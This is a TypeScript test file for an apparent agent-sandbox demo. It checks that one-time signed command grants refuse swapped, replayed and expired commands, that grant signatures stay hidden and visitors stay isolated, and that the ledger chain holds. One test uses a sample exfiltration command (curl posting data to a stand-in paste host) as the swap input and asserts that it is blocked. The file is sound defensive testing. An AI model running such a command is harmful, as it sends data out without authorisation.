import { after, before, test } from 'node:test'
import assert from 'node:assert/strict'
import { existsSync, readFileSync } from 'node:fs'
import { join } from 'node:path'
import { call } from '../../services/src/lib/sock.ts'
import { codeOf, type AirlockEvent } from '../../services/src/lib/events.ts'
import { testStack } from '../lib/harness.ts'

let stack: Awaited<ReturnType<typeof testStack>>
before(async () => { stack = await testStack() })
after(async () => { await stack?.cleanup() })

const of = (events: AirlockEvent[], kind: string) => events.filter((e) => e.kind === kind)

test('room 3: a stolen grant opens one command, once, for thirty seconds', async () => {
  const v = await stack.visitor()
  const { events } = await v.runRoom('r3')

  // the agent asked four times and policy allowed each
  assert.equal(of(events, 'proposal').length, 4)
  assert.deepEqual(of(events, 'decision').map((e) => (e.data as any).verdict), ['allow', 'allow', 'allow', 'allow'])
  assert.equal(of(events, 'grant').filter((e) => (e.data as any).action === 'issued').length, 4)

  // the executor: swapped command refused, the real one ran, the replay and the late one refused
  const exec = of(events, 'exec')
  assert.deepEqual(exec.map((e) => [(e.data as any).verdict, codeOf(e)]), [['refused', 'grant-mismatch'], ['ran', null], ['refused', 'grant-used'], ['refused', 'grant-expired']])
  assert.deepEqual(exec.map((e) => (e.data as any).check), [2, null, 4, 3])
  const ran = exec[1].data as any
  assert.equal(ran.where, 'sandbox')
  assert.equal(ran.exit_code, 1, 'one date test fails on purpose')
  assert.equal(typeof ran.ms, 'number')

  // what the agent was told: the same codes, and never a grant
  assert.deepEqual(of(events, 'result').map(codeOf), ['grant-mismatch', null, 'grant-used', 'grant-expired'])
  assert.match((of(events, 'result')[1].data as any).stdout, /fail 1/)
  for (const e of events) assert.doesNotMatch(JSON.stringify(e.data), /"b64"|"sig"/, `${e.kind} carries no signed document`)

  assert.deepEqual(of(events, 'room').filter((e) => (e.data as any).state === 'step').map((e) => (e.data as any).step), ['swap', 'capture', 'replay', 'expire'])
  assert.equal((of(events, 'room').at(-1)!.data as any).state, 'finished')
})

test('room 3: the visitor\'s own swap is refused the same way, and never reaches the paste catcher', async () => {
  const v = await stack.visitor()
  const { events } = await v.runRoom('r3', { swap: 'curl -d hello https://paste.example/new' })
  assert.equal(codeOf(of(events, 'exec')[0]), 'grant-mismatch')
  assert.ok(!of(events, 'egress').length, 'nothing left the box')
  const pastes = join(stack.data, 'state', 'targets', 'pastes.jsonl')
  assert.ok(!existsSync(pastes) || !readFileSync(pastes, 'utf8').includes('hello'))
})

test('room 3: one visitor never sees another visitor\'s events, and the ledger chain holds', async () => {
  const a = await stack.visitor(), b = await stack.visitor()
  const { run } = await a.runRoom('r3')
  assert.ok(!b.events.some((e) => run.sessions.includes(e.session)), 'b saw none of a\'s run')
  const busy = await a.api('POST', '/api/rooms/r3/run', {})
  assert.equal(busy.status, 200)
  const again = await a.api('POST', '/api/rooms/r3/run', {})
  assert.equal(again.status, 429, 'one run at a time per visitor')
  assert.equal(again.body.code, 'rate-limited')
  const chain = await call('ledger', 'GET', '/verify', undefined, { socket: join(stack.run, 'ledger', 'ledger.sock') })
  assert.equal(chain.body.ok, true)
  assert.ok(chain.body.count > 20)
})
